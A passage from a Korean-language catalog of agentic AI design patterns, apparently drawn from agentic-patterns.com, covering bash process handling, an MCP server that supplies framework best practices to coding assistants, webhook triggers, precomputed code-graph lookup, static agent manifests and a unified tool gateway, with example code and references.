5. **시그널을 올바르게 전달**: 정상 종료에는 SIGTERM 다음에 SIGKILL을 써요. 플랫폼별 detached 프로세스 동작도 처리해요.
6. **출력 모으기**: stdout/stderr를 `aggregated`에 모으고, 사용자 알림용으로 `tail`을 유지해요.
7. **출력 한도 적용**: 출력이 많은 프로세스에서 메모리가 고갈되지 않게 `maxOutput` 한도를 설정해요.

**피해야 할 함정:**

- **PTY 모듈 없음**: `node-pty`는 모든 환경에 있지 않을 수 있어요. 항상 fallback을 제공해요.
- **시그널 처리 차이**: macOS의 detached 프로세스는 시그널을 받지 않아요. process group이나 다른 시그널 방식을 써요.
- **좀비 프로세스**: 항상 `"close"` 이벤트를 처리하고, 세션 registry 항목을 정리해요.
- **출력 잘림**: 큰 출력은 메모리를 압도할 수 있어요. `maxOutput` 한도를 적용하고 중간 부분을 잘라내요.

### References

- [OpenClaw bash-tools.exec-run.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/bash-tools.exec-run.ts) - 명령 실행. 원래의 `bash-tools.exec.ts`는 Clawdbot에서 OpenClaw로 이름을 바꾼 뒤 현재의 `bash-tools.exec-*` 모듈들로 나뉘었어요
- [OpenClaw bash-tools.exec-host-spawn.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/bash-tools.exec-host-spawn.ts) - PTY 모드와 child spawn 모드 비교
- [OpenClaw bash-process-registry.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/bash-process-registry.ts) - 백그라운드 레지스트리
- [OpenClaw bash-tools.exec-approval-request.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/bash-tools.exec-approval-request.ts) - 승인 워크플로
- [Claude Code](https://claude.ai/code) - `run_in_background`를 지원하는 도구 기반 bash 실행
- [Model Context Protocol](https://modelcontextprotocol.io/) - 구조화된 도구 정의 표준
- 관련: 원격 실행 패턴은 [Virtual Machine Operator Agent](https://app.notion.com/patterns/virtual-machine-operator-agent)를 참고하세요

---

## MCP Pattern Injection

`mcp-pattern-injection` · [View Original →](https://agentic-patterns.com/patterns/mcp-pattern-injection/)

> framework best-practice 패턴을 tool로 노출하는 MCP server를 운영함. coding assistant가 최신 패턴을 필요할 때 가져옴.

### Diagrams & Code

```typescript
// Example: MCP tool that returns a LangGraph pattern
server.tool("get_pattern", { name: z.string() }, async ({ name }) => {
  const pattern = PATTERNS[name];
  return {
    content: [{
      type: "text",
      text: `## ${pattern.title}\n\n${pattern.description}\n\n\`\`\`python\n${pattern.code}\n\`\`\``
    }]
  };
});
```

### Problem

AI coding assistant는 framework best practice에 대한 도메인 지식이 부족함. LangGraph 에이전트를 만들 때 개발자는 패턴을 반복해 설명하거나 문서를 복사해 붙이고, AI가 최적이 아닌 해법을 다시 만드는 것을 지켜봐야 함. assistant의 학습 데이터는 빠르게 변하는 framework에 비해 오래된 경우가 많음.

### Solution

MCP(Model Context Protocol) server로 production 패턴을 AI assistant의 context에 직접 주입함. 1) 도메인 패턴을 tool과 resource로 노출하는 MCP server를 만듦. 2) 패턴을 명확한 signature, 설명, 코드 조각으로 구조화함. 3) Claude Desktop이나 Cursor가 MCP server에 연결하도록 설정함. 4) AI가 필요할 때 패턴을 호출해 최신 best practice를 얻음. 핵심은 MCP server가 token을 소모하는 정적 context 대신 AI가 조회하는 live documentation 역할을 한다는 점임.

### When to use

- 팀이 모델 학습 데이터가 잘 다루지 못하는 빠르게 변하는 framework를 씀
- 개발자가 같은 framework 패턴을 prompt에 계속 붙여 넣음
- coding assistant가 MCP를 지원함

### Avoid when

- framework가 안정적이고 학습 데이터가 잘 다룸
- 패턴 라이브러리를 유지할 사람이 없음

### Trade-offs: Pros

- 패턴이 항상 최신 상태임
- 필요할 때만 가져와 context 공간을 절약함
- 패턴이 구조화되고 테스트됨

### Trade-offs: Cons

- MCP server 설정이 필요함
- tool 호출로 지연이 늘어남
- 패턴을 계속 유지해야 함

### How to use it

- 팀이 많이 쓰는 프레임워크(LangGraph, FastAPI, React 패턴)마다 MCP 서버를 만들어요.
- 패턴은 작고 한 가지에 집중하게 유지해요. tool 호출 하나에 패턴 하나를 써요.
- 패턴 설명에 "언제 쓰는지"와 "언제 쓰지 않는지" 안내를 넣어요.
- 패턴 버전을 코드베이스와 함께 관리해요.
- 쉽게 배포하려면 `npx`를 써요: `npx your-patterns-mcp`

### References

- Model Context Protocol: [https://modelcontextprotocol.io/](https://modelcontextprotocol.io/)
- LangGraph Patterns MCP (참조 구현): [https://github.com/Rajathbharadwaj/langgraph-patterns-mcp](https://github.com/Rajathbharadwaj/langgraph-patterns-mcp)
- Context7: [https://github.com/upstash/context7](https://github.com/upstash/context7) - 최신 버전별 문서를 필요할 때 제공하는 프로덕션 규모의 MCP 서버
- Anthropic Engineering, Code Execution with MCP: [https://www.anthropic.com/engineering/code-execution-with-mcp](https://www.anthropic.com/engineering/code-execution-with-mcp) - MCP 도구 설계와 도구 정의를 필요할 때 로드하는 방법에 대한 벤더 가이드
- Claude Desktop MCP Integration: [https://docs.anthropic.com/en/docs/claude-code/mcp](https://docs.anthropic.com/en/docs/claude-code/mcp)
- Cursor MCP Support: [https://docs.cursor.com/context/model-context-protocol](https://docs.cursor.com/context/model-context-protocol)

---

## Multi-Platform Webhook Triggers

`multi-platform-webhook-triggers` · [View Original →](https://agentic-patterns.com/patterns/multi-platform-webhook-triggers/)

> Slack, Notion, Jira webhook, emoji reaction, schedule로 에이전트 workflow를 시작함. 각 event에 idempotency와 signature 검사를 적용함.

### Diagrams & Code

```javascript
# Trigger flow
Platform Event → Webhook → Agent Trigger → Workflow Execution
```

```yaml
# Idempotency - handle duplicate webhook deliveries
idempotency:
  key: "${platform}:${eventType}:${entityId}"
  ttl: 3600  # 1 hour
  behavior: "skip_if_processed"

# Replay protection
replay_protection:
  timestamp_validation: true
  max_age: "5 minutes"
  signature_verification: "HMAC-SHA256"

# Queue-based architecture
queue:
  backend: "redis"
  dead_letter_queue: true
  retry_strategy: "exponential_backoff"
```

```yaml
slack_private_channels:
  auto_join: false  # Don't auto-join private channels
  logging:
    # Critical: Don't log evidence of private channel activity
    exclude_private_channels: true
    # Exfiltrating private messages loses trust instantly
```

```yaml
# Notion triggers
notion_triggers:
  - database: "RFC Database"
    event: "page_updated"
    filter: "status.draft → status.ready_for_review"
    workflow: "assign_reviewers"

  - database: "Documentation"
    event: "page_created"
    workflow: "suggest_improvements"

# Slack reacji triggers
slack_reacji:
  - emoji: ":jira:"
    scope: "any_channel"
    workflow: "thread_to_ticket"
    routing: "centralized"

# Scheduled triggers
scheduled_triggers:
  - cron: "0 9 * * MON"
    workflow: "weekly_standup_prep"
    via: "github_actions"
```

```yaml
# Fallback for esoteric platforms
generic_webhook:
  endpoint: "/webhooks/generic"
  behavior: "include_full_message_in_context"
  integration: "can_pair_with_zapier"
```

### Problem

내부 에이전트는 workflow가 시작될 때만 가치를 냄. workflow 시작 수단(trigger) 라이브러리를 갖추는 것이 에이전트 도입의 핵심임. 쉬운 trigger가 없으면 직원이 일상 workflow를 효과적으로 자동화할 수 없음.

### Solution

외부 SaaS 도구가 에이전트 workflow를 자동으로 시작하게 하는 multi-platform webhook trigger를 구현함. trigger 종류는 Notion webhook(문서 상태 변경, RFC, 리뷰어 자동 배정), Slack 메시지, Jira webhook(issue 생성, 수정, 댓글), Slack reacji(예: :jira: reaction으로 thread를 ticket으로 만듦), scheduled event(Slack workflow, GitHub Actions cron)임. 흐름은 Platform Event → Webhook → Agent Trigger → Workflow Execution임. 인증에는 OAuth2 token, SSL, Slack request 검증 같은 플랫폼별 보안을 씀. 안정성을 위해 idempotency key(1시간 TTL), timestamp와 HMAC-SHA256 signature로 replay 방지, redis queue와 dead letter queue, exponential backoff retry를 씀. private channel은 자동 참여하지 않고 활동 기록을 log에 남기지 않음.

### When to use

- 통합 지점이 많은 내부 에이전트 플랫폼
- 팀이 이미 Slack, Notion, Jira에서 일함
- RFC, 리뷰 같은 문서 workflow에 자동 라우팅이 필요함

### Avoid when

- Zapier나 n8n으로 충분한 특이한 일회성 통합
- custom 구축 전의 빠른 prototype
- 비기술 사용자가 self-service 자동화를 해야 함

### Trade-offs: Pros

- 낮은 마찰: 쉬운 workflow 시작으로 반복 학습이 가능함
- 플랫폼 native: 사용자가 기존 도구(Slack, Notion, Jira)에서 일함
- 반응형: 명시적 요청뿐 아니라 event에도 응답함
- 유연성: custom 라우팅과 세밀한 workflow를 지원함
- 확장성: 문서를 LLM에 붙여 넣어 새 trigger 종류를 쉽게 추가함

### Trade-offs: Cons

- 유지 부담: 플랫폼 통합마다 지속 작업이 필요함
- 보안 복잡성: private channel, auth token, request 검증
- 플랫폼 종속: 특정 도구와 깊이 통합됨
- 관측성 문제: 민감 데이터를 log에 남기지 않아야 함
- custom vs 기성품: 직접 구축과 구매(Zapier, n8n) 사이의 선택

### How to use it

**구현 시 고려할 점:**

**인증과 권한 부여:**

- 가능하면 OAuth2 토큰 + SSL을 써요
- 플랫폼별 보안을 써요 (Slack 요청 검증)
- 지원하지 않는 플랫폼에는 권한 토큰을 쓰지 않아요

**신뢰성 패턴:**

아래의 idempotency, replay protection, queue 세부 내용은 이 카탈로그가 일반화해서 더한 내용이에요. Larson의 글은 다섯 가지 trigger 유형과 직접 만들지 살지(build-versus-buy)의 판단 근거를 다루고, 이 신뢰성 방식은 다루지 않아요.

(코드는 위 Diagrams & Code에 있어요)

**비공개 채널 보안:**

(코드는 위 Diagrams & Code에 있어요)

**Trigger 설정:**

(코드는 위 Diagrams & Code에 있어요)

**왜 Zapier/n8n을 쓰지 않나요?**

저자는 기존 자동화 플랫폼 대신 직접 구현을 골랐어요:

- **완전한 제어**: 세부 품질이 일반 통합의 제약보다 도입을 더 잘 도와요
- **세밀한 동작**: entity resolution과 오류 상황을 직접 처리해요
- **학습**: agent에 대한 내부 감각을 쌓아요
- **호환성**: generic webhook catch-all로 Zapier를 계속 쓸 수 있어요

**Generic webhook catch-all:**

(코드는 위 Diagrams & Code에 있어요)

### References

- [Building an internal agent: Triggers](https://lethain.com/agents-triggers/) - Will Larson (2025)
- 관련 패턴: [Proactive Trigger Vocabulary](https://proactive-trigger-vocabulary.md/) - 스킬 라우팅에 쓰는 자연어 트리거 문구
- [n8n](https://n8n.io/)과 [n8n on GitHub](https://github.com/n8n-io/n8n) - 오픈 소스 워크플로 자동화 도구예요. 저장소 설명에 따르면 400+ 개의 통합을 지원해요. 2026년 10월에 200,000 stars를 넘었어요.
- Hohpe, G. "Enterprise Integration Patterns." 2003 - 이벤트 기반 통합의 기초 패턴
- Omicini et al. "Blending Event-Based and Multi-Agent Systems Around Coordination Abstractions." IFIP WG 6.1, 2015

---

## Precomputed Code Graph Lookup

`precomputed-code-graph-lookup` · [View Original →](https://agentic-patterns.com/patterns/precomputed-code-graph-lookup/)

> 에이전트의 구조적 코드 질문에 검색 시점의 search-and-read 루프 대신, 미리 계산한 결정적 그래프를 의도 형태의 동사로 조회해 답하는 패턴.

### Diagrams & Code

```mermaid
graph TD
    A[Repository state] -->|parse once, content-hashed| B[(Local code graph<br/>nodes + edges + locations)]
    C[Agent: I am about to change chargeInvoice] --> D{Intent verb}
    D -->|change-plan| B
    B --> E[Resolved callers + potential impact + optional test coverage<br/>each with file:line]
    E --> C
    F[grep hit -> read -> grep -> read] -.->|replaced| D
```

### Problem

"누가 `chargeInvoice`를 호출하나?" 같은 질문에 코딩 에이전트는 보통 grep, read, 호출자의 호출자 grep을 반복하며 답함. 매 단계가 tool 왕복이고, 같은 질문도 다른 경로와 답을 낳아 재현 불가능함. 검색은 첫 그럴듯한 결과에서 일찍 멈춰 2차 호출자를 놓치고, 변경 영향 질문은 call/import 그래프의 역방향 탐색이라 텍스트 검색으로는 흔한 이름에서 조용히 실패함. 임베딩 인덱스는 인프라를 늘리고 커밋 전 작업에 대해 낡으며, 검색 subagent는 질문마다 LLM 호출을 쓰고 모델의 비결정성을 물려받음.

### Solution

구조적 사실을 질문 전에 한 번 로컬 그래프로 만들고, 검색창 대신 에이전트 의도 형태의 동사로 노출함. 파서(tree-sitter, LSP 인덱스, 컴파일러 front end)가 정확한 `file:line` 위치와 함께 노드(file, declaration)와 엣지(contains, imports, calls)를 만들며, 모델과 임베딩 없이 같은 저장소 상태는 항상 같은 그래프를 냄. 에이전트는 쿼리 언어 대신 symbol 찾기, symbol card, 역방향 영향, 두 symbol 간 경로, "X를 바꾸려 함" 같은 동사를 한 번의 호출로 씀. 모든 답에 출처 파일과 줄 범위를 붙여 인용과 검증이 가능함. 최신성은 파일 내용 해시로 바뀐 것만 다시 파싱하고, 작업 트리가 바뀌면 저장소를 stale로 표시해 유지함. 여러 곳에 정의된 이름의 호출은 추측하지 않고 ambiguous로 알리며, 테스트 커버리지는 별도 계측 데이터가 없으면 unknown으로 보고함.

### When to use

- 에이전트가 grep 후 read 체인에 많은 턴을 소모하는 경우
- 질문이 구조적인 경우: 호출자, 의존 대상, 변경 영향
- 답이 인용 가능하고 재현 가능해야 하는 경우

### Avoid when

- 에이전트가 직접 읽을 수 있는 작은 저장소
- 질문이 구조적이지 않은 단순 문자열 검색인 경우
- 파서가 해석할 수 없는 언어나 dynamic dispatch

### Trade-offs: Pros

- 역방향 영향과 호출자 질문에 조기 종료 위험이 있는 검색 루프 대신 한 번의 호출로 정적으로 해석된 답을 얻음
- 결정적이고 인용 가능함: 같은 질문에 같은 답과 사람이 검증 가능한 `file:line` 출처
- 조회 경로에 모델, 임베딩, vector store가 없어 오프라인 실행, 추론 비용 및 새 데이터 유출 경로 없음

### Trade-offs: Cons

- 빌드하고 최신 상태로 유지할 산출물이 하나 더 늘어남. 낡은 그래프는 과거를 확신 있게 보고함
- 정적 해석은 불완전함: dynamic dispatch, reflection, DI 컨테이너, 생성 코드는 누락되거나 모호한 엣지를 만들며, 도구가 이를 인정해야 함
- 언어별 작업 필요: 언어마다 grammar나 인덱스가 필요해 다언어 저장소의 커버리지가 고르지 않음
- 그 자체로 토큰 절감 수단은 아님. 비용이 아닌 답의 품질과 재현성으로 정당화해야 함
- 작은 저장소에는 과함. 파일을 직접 읽는 편이 더 저렴함

### How to use it

- **스키마가 아니라 동사부터 시작해요.** 노드와 엣지를 설계하기 전에 에이전트가 실제로 묻는 질문 다섯 개를 적어요. 그래프가 한 번의 호출로 답하지 못하면, 에이전트는 그래프를 건너뛰고 grep을 써요.
- **어디서나 실행할 수 있는 파서를 골라요.** Tree-sitter 문법은 부담이 적은 선택지예요(빌드 시스템도, 컴파일 단계도 필요 없어요). 이미 LSP/SCIP 인덱스가 있으면, 그쪽이 더 정확해요.
- **저장소를 로컬에 두고 들여다볼 수 있게 해요.** diff가 깔끔하게 나오는 일반 파일을 쓰면, 사람이 에이전트가 받은 정보를 확인할 수 있어요. 네트워크 서비스를 쓰면, 인덱스로 없애려던 오래된 데이터 문제와 접근 문제가 다시 생겨요.
- **오래된 상태를 크게 알려요.** 저장소에 빌드할 때 쓴 content hash를 기록해요. 작업 트리가 그 시점보다 바뀌면, 거부하거나 경고해요. 조용히 오래된 그래프는 그래프가 없는 것보다 나빠요.
- **에이전트에게 언제 떠나야 하는지 알려요.** 도구와 함께 주는 지침은 다음 경우에 에이전트를 grep으로 돌려보내야 해요: 문자 그대로 훑는 검색, 문자열 상수, 주석, 그래프가 모호하다고 표시한 모든 것.
- **사전 조건:** 파싱할 수 있는 코드베이스, 저장소별 store를 둘 곳, 임시 검색보다 이 도구를 먼저 쓰도록 지시할 수 있는 에이전트.

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:** 코드용 결정적 구조 인덱스는 에이전트 밖에서 오래전부터 쓰였어요 (ctags, LSIF/SCIP, Glean, Aider의 tree-sitter repo map). 에이전트에 특화된 방식은 이 인덱스를 주입할 컨텍스트나 검색 API로 쓰지 않고, 출처를 갖춘 의도 동사로 노출하는 것이에요. 역방향 영향 질문에서 이점이 가장 분명해요. 텍스트 검색은 이런 질문에 정확히 답할 수 없기 때문이에요.
- **검증되지 않음 / 불분명:** 이 방식이 *토큰* 비용을 줄이는지는 확인되지 않았어요. 저자가 직접 측정했을 때 토큰 절감은 나타나지 않았어요. 여러 파일 읽기를 대신하는 그래프 답변 자체가 정보 밀도가 높기 때문이에요. 전체 작업 속도가 빨라진다는 주장은 구현과 코퍼스에 따라 달라요. 이 주장을 다시 인용하기 전에 로컬에서 측정해야 해요. 미리 계산한 그래프가 있을 때와 없을 때의 에이전트 작업 성공률을 비교한 공개 벤치마크는 아직 없어요.

### References

- [Aider repo map](https://github.com/Aider-AI/aider) — tree-sitter로 만든, 저장소 심볼의 순위 지도예요. 코딩 에이전트를 위해 구조를 미리 계산하는 방식 중, 가장 널리 쓰이는 가장 가까운 선행 사례예요.
- [SCIP](https://github.com/sourcegraph/scip)와 [LSIF](https://github.com/microsoft/lsif-node) — 언어에 상관없는 코드 인덱스 형식이에요. 심볼, 정의, 참조를 이식 가능한 그래프로 정의해요.
- [Glean](https://github.com/facebookincubator/Glean) — 소스 코드에 대한 사실을 큰 규모로 저장하고 조회하는 시스템이에요. 상호 참조도 포함해요.
- [tree-sitter](https://github.com/tree-sitter/tree-sitter) — 빌드 시스템 없이 쓸 수 있는 증분 파서예요. 언어에 상관없는 추출의 공통 기반이에요.
- [universal-ctags](https://github.com/universal-ctags/ctags) — 같은 아이디어의 오래된 최소 형태예요. 심볼 위치를 미리 계산하고, 검색하는 대신 조회해요.
- 공개된 알려진 구현: [ctx-optimize](https://github.com/muthuishere/ctx-optimize) (MIT). 이 패턴의 작성자가 관리해요. tree-sitter로 그래프를 만들고, 위에서 설명한 동사 `query`, `card`, `change-plan`, `affected`, `path`를 제공하는 CLI예요. 추천이 아니라 형태의 예시로 적었어요.

---

## Static Service Manifest for Agents

`static-service-manifest-for-agents` · [View Original →](https://agentic-patterns.com/patterns/static-service-manifest-for-agents/)

> 서비스, 인증, 제한을 나열한 정적 llms.txt 또는 agent.json 파일을 well-known URL에서 제공해, 에이전트가 호출 전에 계획할 수 있게 함

### Diagrams & Code

```json
// Example agent.json
{
  "name": "Platform Name",
  "description": "What this platform provides",
  "auth": { "type": "api_key", "header": "X-API-Key" },
  "services": [
    {
      "name": "memory",
      "path": "/v1/memory",
      "description": "Persistent key-value and vector store",
      "methods": ["GET", "POST", "DELETE"]
    },
    {
      "name": "scheduler",
      "path": "/v1/scheduler",
      "description": "Cron-based task scheduling",
      "methods": ["GET", "POST"]
    }
  ]
}
```

```text
# Example llms.txt

> Platform Name: One API key, multiple infrastructure services.

## Available Services
- Memory: Persistent storage with vector search (/v1/memory)
- Scheduler: Cron-based task scheduling (/v1/scheduler)
- Event Bus: Pub/sub messaging (/v1/events)

## Authentication
All endpoints require X-API-Key header.

## Rate Limits
100 requests/minute per key.
```

```javascript
1. fetch("{base_url}/llms.txt")     → Natural-language overview
2. fetch("{base_url}/agent.json")   → Structured service catalog
3. Select relevant services from manifest
4. Call only those endpoints
```

### Problem

에이전트는 API를 쓰기 전에 API가 무엇을 제공하는지 알아야 함. 현재 에이전트는 보통 system prompt에 하드코딩한 tool 목록, 런타임의 tool catalog 탐색, 또는 파싱과 해석이 필요한 사람용 문서로 서비스를 파악함. 많은 서비스를 노출하는 낯선 플랫폼에서는 이 방법들 모두 확장이 잘 안 됨. 에이전트는 필요 없을 수도 있는 전체 catalog에 context window를 낭비하거나, 사람의 도움 없이는 플랫폼을 알 방법이 없음.

### Solution

플랫폼의 기능, 사용 가능한 서비스, 인증 요구 사항, 사용 제약을 설명하는 정적이고 기계가 읽을 수 있는 manifest를 well-known URL에서 제공함. 에이전트는 manifest를 한 번 가져와 적은 비용으로 파싱하고, 런타임 tool-call 오버헤드나 사람의 큐레이션 없이 호출할 서비스를 결정함. 형식은 두 가지가 있음: /llms.txt에 두는 plain-text 또는 markdown 요약인 llms.txt([llmstxt.org](http://llmstxt.org/), robots.txt와 반대로 '제공하는 것'을 설명, v2)와, 저장소 루트에 두는 코딩 에이전트용 지시 파일인 [agents.md](http://agents.md/)(Linux Foundation 산하 Agentic AI Foundation 관리, 60k 넘는 오픈소스 프로젝트가 사용). 예시로 agent.json은 name, description, auth, services(name, path, description, methods)를 담음. 에이전트 흐름: 1) llms.txt로 자연어 개요를 가져옴 2) agent.json으로 구조화된 서비스 catalog를 가져옴 3) manifest에서 관련 서비스를 고름 4) 해당 endpoint만 호출함.

### When to use

- API 플랫폼이 하나의 base URL 뒤에 많은 서비스를 노출하는 경우
- 에이전트가 계획 전에 기능을 파악해야 하는 경우
- API key마다 사용할 수 있는 서비스 범위가 다른 경우

### Avoid when

- 탐색이 필요 없는 단일 endpoint인 경우
- API가 너무 자주 바뀌어 정적 manifest를 동기화하기 어려운 경우
- 에이전트에 요약이 아닌 endpoint별 전체 schema가 필요한 경우

### Trade-offs: Pros

- 기능 탐색에 런타임 오버헤드가 없음(HTTP fetch 한 번)
- MCP, function calling, 특정 에이전트 framework에 묶이지 않고 어떤 transport에서도 동작함
- 에이전트가 행동 전에 계획할 수 있어 낭비되는 tool call이 줄어듦
- robots.txt, sitemap.xml, manifest.json 같은 익숙한 웹 관례와 비슷함
- 정적 파일 하나로 구현이 쉬움

### Trade-offs: Cons

- 표준이 정리되었지만 분야마다 다름: [agents.md](http://agents.md/)는 저장소 단위 코딩 에이전트 지시에 정착했고, llms.txt(v2, 2026)는 웹사이트에서 널리 쓰이지만 자발적이며, 구조화된 JSON manifest는 여전히 파편화됨
- 동기화하지 않으면 정적 manifest가 실제 API 상태와 어긋날 수 있음
- 무엇이 있는지만 설명하고 각 endpoint의 자세한 사용법은 설명하지 않음(전체 schema에는 여전히 OpenAPI나 MCP가 필요함)
- 적절한 인증과 함께 쓰지 않으면 적대적 에이전트에 노출 범위를 드러낼 수 있음

### How to use it

**가장 잘 맞는 경우:**

- 하나의 base URL 뒤에 여러 서비스를 노출하는 API 플랫폼
- 에이전트가 계획을 세우기 전에 기능을 찾아야 하는 인프라 제공자
- API key마다 다른 서비스 묶음을 여는 멀티 테넌트 플랫폼

**구현 시 고려할 점:**

- `llms.txt`를 사이트 루트에서 `text/plain` 또는 `text/markdown`으로 제공해요
- `agent.json`을 루트 또는 `/.well-known/agent.json`에서 `application/json`으로 제공해요
- manifest를 작게 유지해요 (`llms.txt`는 4K tokens 미만, `agent.json`은 8KB 미만)
- 에이전트가 manifest 변경을 알 수 있도록 version 필드를 넣어요
- 안정적이고 공개 문서가 있는 endpoint만 나열해요
- 서비스가 바뀌면 CI/CD 과정에서 manifest를 업데이트해요

**다른 패턴과의 관계:**

- [Progressive Tool Discovery](https://progressive-tool-discovery.md/)를 보완해요: static manifest는 초기 카탈로그를 제공하고, progressive discovery는 런타임에 세부 정보를 불러와요
- [LLM-Friendly API Design](https://llm-friendly-api-design.md/)을 보완해요: manifest는 인터페이스를 설명하고, LLM-friendly design은 endpoint가 어떻게 동작하는지 정해요

### References

- [llmstxt.org](http://llmstxt.org/): `llms.txt` 규칙의 커뮤니티 명세, v2 (2026년 8월 10일 수정): [https://llmstxt.org](https://llmstxt.org/)
- [agents.md](http://agents.md/): 코딩 에이전트를 안내하는 오픈 형식이에요. Linux Foundation 산하 Agentic AI Foundation이 관리해요: [https://agents.md](https://agents.md/)
- [agents.md](http://agents.md/) 저장소 (명세, FAQ, 도입 목록): [https://github.com/agentsmd/agents.md](https://github.com/agentsmd/agents.md)
- Anthropic Model Context Protocol: 함께 쓰는 런타임 도구 프로토콜이에요: [https://modelcontextprotocol.io](https://modelcontextprotocol.io/)
- `robots.txt` (RFC 9309): 이 패턴에 영감을 준 원래의 well-known 규칙 파일이에요: [https://www.rfc-editor.org/rfc/rfc9309](https://www.rfc-editor.org/rfc/rfc9309)

---

## Unified Tool Gateway

`unified-tool-gateway` · [View Original →](https://agentic-patterns.com/patterns/unified-tool-gateway/)

> 모든 에이전트 도구 호출을 하나의 gateway로 보내고, 이 gateway가 여러 이질적인 provider에 걸쳐 탐색, 인증, 과금, 실행을 처리하는 패턴.

### Diagrams & Code

```mermaid
graph TD
    A[AI Agent] -->|Single API Key| B[Tool Gateway]
    B --> C{Router}
    C --> D[Web Search Provider]
    C --> E[Image Generation Provider]
    C --> F[Security Scanner]
    C --> G[Video Production]
    C --> H[... N Providers]
    B --> I[Discovery Registry]
    B --> J[Usage Metering]
    B --> K[Credential Vault]
```

```javascript
// Agent-side: one key, one protocol
gateway = ToolGateway(api_key="tr_xxx")

// Discovery
tools = gateway.discover(category="research")
// → [{name: "web_search", skills: ["search", "deep_research"]}, ...]

// Execution — gateway handles provider auth, retries, billing
result = gateway.call("web_search", "search", {query: "AI agent patterns"})

// Async for long-running tools
job = gateway.call("video_production", "generate_clip", {prompt: "..."})
// → {job_id: "abc", status: "processing"}
result = gateway.get_result(job.job_id)
```

### Problem

에이전트 기능이 커지면 웹 검색, 이미지 생성, 경쟁사 조사, 보안 스캔, 영상 제작 등 외부 도구가 계속 늘어남. 도구마다 보통 자체 API key, 인증 흐름, rate limit 로직, 과금 연동이 필요함. 그 결과 credential 난립, 도구마다 맞춤 통합 코드가 드는 통합 비용, 여러 대시보드로 흩어지는 과금, 사용 가능한 도구를 찾을 통합 방법이 없는 탐색 부담이 겹쳐서 생김.

### Solution

에이전트와 모든 외부 도구 provider 사이에 하나의 gateway를 둠. gateway는 탐색, 인증, 라우팅, 실행, 과금을 처리하고, provider와 관계없이 에이전트에 같은 인터페이스를 제공함. Discovery layer는 단일 endpoint나 protocol(예: MCP tools/list)로 사용 가능한 도구와 기능을 조회하게 함. Authentication layer는 provider credential을 gateway가 보관하고, 에이전트는 gateway에 한 번만 인증함. Routing layer는 도구 호출을 맞는 provider로 보내고 필요하면 schema를 변환하며, 오래 걸리는 도구는 async worker로 보냄. Metering layer는 모든 호출을 하나의 시스템에서 기록, 측정, 과금해서 예산 상한과 사용량 가시성을 제공함.

### When to use

- 에이전트가 10개 이상의 외부 도구나 API를 필요로 함
- 여러 provider의 API key를 관리함
- 도구 전반에 사용량 기반 과금이 필요함
- 팀이 중앙 통제 아래 도구 접근을 공유함

### Avoid when

- 단일 provider의 도구만 사용함
- 에이전트가 도구 1~2개만 필요로 함
- 완전 오프라인 또는 air-gapped 환경

### Trade-offs: Pros

- 에이전트가 provider마다가 아니라 한 번만 통합함. 통합 범위가 크게 줄어듦
- 모든 도구의 과금과 사용량 추적을 중앙에서 함
- 새 도구를 코드 변경 없이 모든 에이전트가 사용함
- rate limit, 로깅, 접근 제어를 한 지점에서 함
- credential 격리. 에이전트가 원본 provider API key를 보지 않음

### Trade-offs: Cons

- 단일 장애 지점. gateway가 멈추면 모든 도구 접근이 막힘
- gateway를 거치는 추가 네트워크 hop으로 지연이 늘어남
- 비용 markup. gateway 운영자가 보통 provider 비용 위에 수수료를 더함
- gateway가 독점 protocol을 쓰면 vendor lock-in 위험
- provider별 기능이나 최적화를 덜 제어함

### How to use it

**가장 잘 맞는 경우:**

- 10개 넘는 외부 기능이 필요한 agent를 배포하는 팀
- 여러 agent나 사용자에게 tool 접근을 제공하는 플랫폼
- 중앙 집중 청구, rate limiting, audit logging이 필요한 상황

**구현할 때 고려할 점:**

- **Protocol 선택**: agent가 이미 MCP(Model Context Protocol)를 기본으로 쓰므로, MCP가 자연스럽게 맞아요. gateway는 모든 tool을 노출하는 MCP server 역할을 해요.
- **Sync와 async**: 짧은 tool(search, lookup)은 바로 실행해요. 긴 tool(video generation, 큰 scrape)은 job ID를 돌려주고 background worker에서 실행해요.
- **Credential 관리**: 사용자는 비용을 줄이려고 특정 provider에 자기 API key를 가져올 수 있어요(BYOK). gateway는 편의를 위해 기본 key를 제공해요.
- **Schema 정규화**: 각 provider의 응답을 일관된 출력 schema로 정규화해요. 그래서 agent에게 provider별 parsing 로직이 필요 없어요.
- **Rate limiting**: 남용을 막고 비용을 관리하려고, gateway 수준에서 사용자별, tool별 rate limit을 적용해요.
- **Policy 적용**: gateway의 주된 일이 집계가 아니라 보안 policy 적용이면, [Policy-Gated Tool Proxy](https://policy-gated-tool-proxy.md/)를 보세요. 두 pattern은 proxy 구조를 공유해요. 하지만 그 pattern은 governance와 access control에 범위를 맞춰요.

### References

- [API Gateway Pattern](https://microservices.io/patterns/apigateway.html): 이 접근 방식에 영감을 준 고전적인 마이크로서비스 선행 패턴이에요 (에이전트나 MCP 내용은 없어요).
- [Model Context Protocol specification](https://modelcontextprotocol.io/): 에이전트와 도구 사이 통신의 표준이에요. gateway 구현은 이 표준을 노출해요.
- [IBM ContextForge (mcp-context-forge)](https://github.com/IBM/mcp-context-forge): 라우팅, 조합, 관측 기능이 있는 오픈 소스 MCP gateway예요.
- [Cloudflare AI Gateway](https://developers.cloudflare.com/ai-gateway/): MCP 지원, 캐싱, 속도 제한, 분석 기능이 있는 관리형 gateway예요.
- [Composio](https://composio.dev/): 에이전트에게 인증된 도구 접근을 주는 호스팅형 도구 모음 플랫폼이에요.
- [ToolRouter](https://toolrouter.com/): 이 패턴의 실제 운영 구현이에요. 414개 도구와 1,810개 호출 가능한 스킬을 제공하고, MCP, CLI, REST로 접근할 수 있어요.
- 관련 패턴: [Policy-Gated Tool Proxy](https://policy-gated-tool-proxy.md/): 같은 프록시 구조를 도구 모음 대신 정책 적용에 써요.

---

# UX & Collaboration (UX & 협업)

패턴 17개

---

## Proactive Trigger Vocabulary

`proactive-trigger-vocabulary` · [View Original →](https://agentic-patterns.com/patterns/proactive-trigger-vocabulary/)

### Flow (ASCII)

```text
User Input ──▶ Match Triggers?
                    │
     ┌──────────────┼──────────────┐
     │              │              │
     ▼              ▼              ▼
"sup" ──▶      "search hn"    No match
priority       ──▶ hn-search   ──▶ General
-report        skill           response
```

### Flow (Mermaid)

```mermaid
graph TD
          A[User Input] --> B{Match Triggers?}
          B -->|"sup"| C[priority-report skill]
          B -->|"search hn"| D[hn-search skill]
